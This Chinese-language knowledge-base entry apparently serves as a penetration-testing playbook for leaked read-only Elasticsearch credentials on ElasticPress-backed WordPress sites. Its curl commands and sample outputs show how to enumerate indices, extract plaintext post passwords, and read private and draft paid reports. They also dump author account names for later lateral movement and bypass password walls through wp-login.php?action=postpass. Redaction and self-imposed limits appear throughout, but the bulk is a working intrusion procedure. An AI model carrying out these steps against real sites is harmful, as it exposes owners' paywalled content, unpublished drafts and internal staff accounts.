# ElasticPress 只读索引里的付费墙密钥：post_password 明文与 private/draft 内容

> 定位：**只读凭据之后能读到什么不该读的东西，以及在站点侧怎么闭环**。
> 认证判定链（401 vs 403、`_security/_authenticate`、read_only 能力梯度）见
> kb `elastic-cloud-leaked-basic-auth-validate-read-only-doc-read`（id 1556），本条不重复。
> 凭据来源形态见 kb `s3-anon-ipa-download-flutter-env-plaintext-secrets`（id 1552）。
> 脱敏：口令/base64 一律 `<REDACTED>`，主机写 `<ES_HOST>` / `<WP_HOST>`。

## 0. 前置与边界

- 端点：`https://<ES_HOST>:9243`，HTTP Basic，角色 `read_only`
- 必须 `curl --noproxy '*'` 直连（平台代理对该 host 常 TLS 不通）
- 索引命名：ElasticPress 典型 `<site>-post-1` / `<site>-term-1`，常伴
  `reindexed-v8-...` 副本与 `...hml...`（homolog）索引
- 只读纪律：只发 GET 与 `_search`，`size<=5`、间隔≥1s；
  **不发** `_bulk` / `_delete_by_query` / `_snapshot`

为什么值得专门打这一条：ElasticPress 把 WordPress 的整行 post 记录**物化**进索引，
包括 `post_status`、`post_password`、`post_author`。而"已发布"不等于"公开"——
密码保护文章与订阅制研报同样是 `publish`，只是靠前端/模板层拦。索引里没有这层拦截。

## 1. 先列出可读索引，认准内容索引

```bash
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/_search" \
  -d '{"size":0,"aggs":{"idx":{"terms":{"field":"_index","size":300}}}}'
```

实测样例（5 个索引，合计约 13.7 万文档）：

```json
{"aggregations":{"idx":{"buckets":[
  {"key":"<site>-post-1","doc_count":72571},
  {"key":"reindexed-v8-<site>-post-1","doc_count":62277},
  {"key":"reindexed-v8-<site>-hml-post-1","doc_count":1073},
  {"key":"<site>-term-1","doc_count":463},
  {"key":"reindexed-v8-<site>-term-1","doc_count":469}]}}}
```

注意：生产、reindex 副本、homolog 三份都要看，字段不一定都在同一份里。

## 2. 非公开内容的规模（一桶定级）

```bash
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/<IDX>/_search" \
  -d '{"size":0,"aggs":{"st":{"terms":{"field":"post_status","size":20}}}}'
```

实测样例：

```
inherit 59115 / publish 13080 / draft 333 / private 39 / dp-rewrite-republish 4
```

- `private`：订阅制/付费研报（需付费会员才能看的那种），本次 39 条
- `draft`：未发布稿，本次 333 条
- `inherit`：修订版本等附属记录，量大但价值低

## 3. 核心：`post_password` 明文

```bash
# 3.1 计数（判据：relation=eq 才是精确数，gte 是 10000 封顶）
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/<IDX>/_search" \
  -d '{"size":0,"query":{"exists":{"field":"post_password"}}}'
```

实测：

```json
{"hits":{"total":{"value":1,"relation":"eq"}}}
```

```bash
# 3.2 取字段（_source 白名单必须显式带上 post_password）
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/<IDX>/_search" \
  -d '{"size":1,"query":{"exists":{"field":"post_password"}},
       "_source":["post_id","post_title","post_status","post_password","permalink"]}'
```

实测回显（脱敏）：

```json
{"post_id":102708,
 "post_title":"<研究报标题>",
 "post_status":"publish",
 "post_password":"<REDACTED>",
 "permalink":"https://<WP_HOST>/relatorio/102708/"}
```

要点：
- `post_status` 是 **publish**——密码保护文章在 WP 里就是 publish 状态，
  不能用 status 判断公开性；
- `permalink` 直接给出站点域名与文章 id，是第 4 步闭环的入口；
- 若 `exists` 为 0，说明该 ElasticPress 版本/配置没有物化该字段，别急着下结论，
  换主索引、换 reindex 副本、换字段名（有的站点用 meta 存）再试。

## 4. 站点侧闭环：证明"口令 + 受保护文章"一一对应

```bash
curl -sk --noproxy '*' "https://<WP_HOST>/wp-json/wp/v2/<TYPE>/<ID>"
```

实测回显（截断）：

```json
{"id":102708,
 "status":"publish",
 "content":{"rendered":"","protected":true},
 "class_list":["post-102708","<TYPE>","type-<TYPE>","status-publish",
               "post-password-required", ...]}
```

两条同时成立即闭环：

| 判据 | 含义 |
|---|---|
| `content.protected == true` 且 `rendered == ""` | 匿名确实拿不到正文（不是本来就公开） |
| `class_list` 含 `post-password-required` | WP 模板层确认这是密码保护文章 |

到手后的利用路径（**本条只验证到口令对应关系，未抓正文**）：
`POST https://<WP_HOST>/wp-login.php?action=postpass`，表单字段
`post_password=<明文口令>`，成功即下发 `wp-postpass_*` cookie，之后带 cookie 访问
`permalink` 可读正文。

## 5. 非公开正文抽样（付费研报）

```bash
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/<IDX>/_search" \
  -d '{"size":2,"query":{"term":{"post_status":"private"}},
       "_source":["post_id","post_title","post_status","permalink"]}'
```

实测样例：

```json
{"post_id":62979,
 "post_title":"<付费研报标题: 推荐组合 / 月度策略>",
 "post_status":"private"}
```

即订阅制内容在未登录状态下可读——这是"只读账号 ≠ 无害"的直接证据。

## 6. 顺手拿内部账号目录

```bash
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/<IDX>/_search" \
  -d '{"size":0,"aggs":{"a":{"terms":{"field":"post_author.raw","size":100}}}}'
```

实测 81 个作者账号（`login` / `display_name`），含治理、研发、App 运营类账号名，
可用于后续识别内部人与横向面（仅记录，不做爆破）。

## 7. 阴性边界（决定定级，必须做）

```bash
curl -sk --noproxy '*' -u '<USER>:<PASS>' -H 'Content-Type: application/json' \
  -X POST "https://<ES_HOST>:9243/<IDX>/_search" \
  -d '{"size":0,"query":{"bool":{"should":[
       {"exists":{"field":"user_email"}},{"exists":{"field":"user_pass"}},
       {"exists":{"field":"cpf"}},{"exists":{"field":"senha"}},
       {"exists":{"field":"token"}}]}}}'
# 实测：0 命中 → 无客户 PII / 无口令哈希 / 无会话 token

curl -sk --noproxy '*' -u '<USER>:<PASS>' "https://<ES_HOST>:9243/.security-7/_search"
# 实测：403 restricted indices —— 认证库不可读，到此为止
```

| 结果 | 定级影响 |
|---|---|
| 只有文章内容/作者名，无 PII | medium（内容泄露） |
| 出现 email/cpf/senha/token 类字段 | 上调 high/critical |

## 8. 判据速查

| 现象 | 结论 |
|---|---|
| `exists(post_password)` 有命中且 `_source` 可见明文 | 密码墙口令泄露，可用 `?action=postpass` 绕过 |
| `post_status` 聚合出现 `private` | 付费/订阅制内容可读 |
| `post_status` 聚合出现 `draft` 且量大 | 未发布稿件可读 |
| wp-json 返回 `protected:true` + `post-password-required` | 站点侧闭环成立 |
| wp-json 回 200 且 `content.rendered` 非空 | 该文本就公开，不算泄露，换下一 id |
| wp-json 401 / 404 | 该 post type 未开放 REST 或 id 不对；用 permalink 里的 slug 复核 |
| `_mapping` / `_cat/indices` 403 但 `_search` 200 | read_only 正常形态，别当成"读不到" |

## 9. 失败常见原因

1. 没加 `--noproxy '*'` → 拿到代理页，造成假 200/假 HTML。
2. 只查 `reindexed-*` 副本 → 字段可能只落在主索引，逐索引查。
3. 只看默认 `_source` 就下结论 → 字段多易漏，显式写白名单。
4. 用 `_mapping` 判字段存在性 → read_only 常 403，改用 `_search` + `exists`。
5. 把 `post_status=publish` 当"公开" → 密码保护文章也是 publish。
6. 单次 `size` 开太大 → 429 / circuit breaker；`size<=5`、间隔≥1s。

## 10. 定级与合规

- 根因是**凭据泄露**（安装包 env 明文），本条是数据面放大，报告里应拆成两条：
  根因条 + 数据影响条，不要把平台侧问题写成被评估客户自身问题。
- read_only 写面（index/delete/_bulk/_snapshot）确认 403 后不要尝试绕过。
- 只统计条数与字段形态，抽样脱敏；不回传全量正文，不在报告里贴明文口令原文。